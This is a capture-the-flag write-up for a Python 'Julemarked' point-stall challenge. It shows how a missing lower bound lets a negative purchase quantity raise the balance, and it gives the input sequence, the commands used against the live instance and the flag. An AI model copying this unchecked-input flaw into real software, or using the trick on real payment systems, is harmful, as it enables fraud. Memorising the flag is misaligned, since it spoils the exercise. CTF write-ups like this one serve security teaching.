# Julemarked

- **ID:** 43
- **Category:** Kom godt i gang (static 35 points) (tag pwn)
- **Type:** pwn (Python service)
- **Files:** `raw/pwn_julemarked.zip` → `work/pwn_julemarked/julemarked.py`, `flag.txt` (local sample)
- **Instance:** Flight Ops, `GET /api/flight_ops/<template>` for challenge 43
- **Flag:** `NC3{julehjælp_med_selvbetjening}`

## Approach

The point stall starts you with 20 points and sells mandelgaven for 100. The
purchase path has no lower bound on the quantity, so a negative purchase
credits your balance:

```
[1] → Antal: -10     # cost = -100, balance 20 -> 120
[2]                # balance >= 100, stall prints flag.txt
```

Against the live instance:

```
./bin/ctf instance 43 create
./bin/talk <host> 1337 --ssl
> 1
> -10
> 2
NC3{julehjælp_med_selvbetjening}
```

## Notes

The relevant lines in `julemarked.py` are `amount = int(input("Antal: "))`,
`cost = amount * 10`, `if cost > balance`, `balance -= cost`. Nothing clamps
`amount`, so a negative cost both passes the affordability check and increases
the balance. The redemption branch only tests `balance < 100`, so any balance of
100 or more unlocks it.
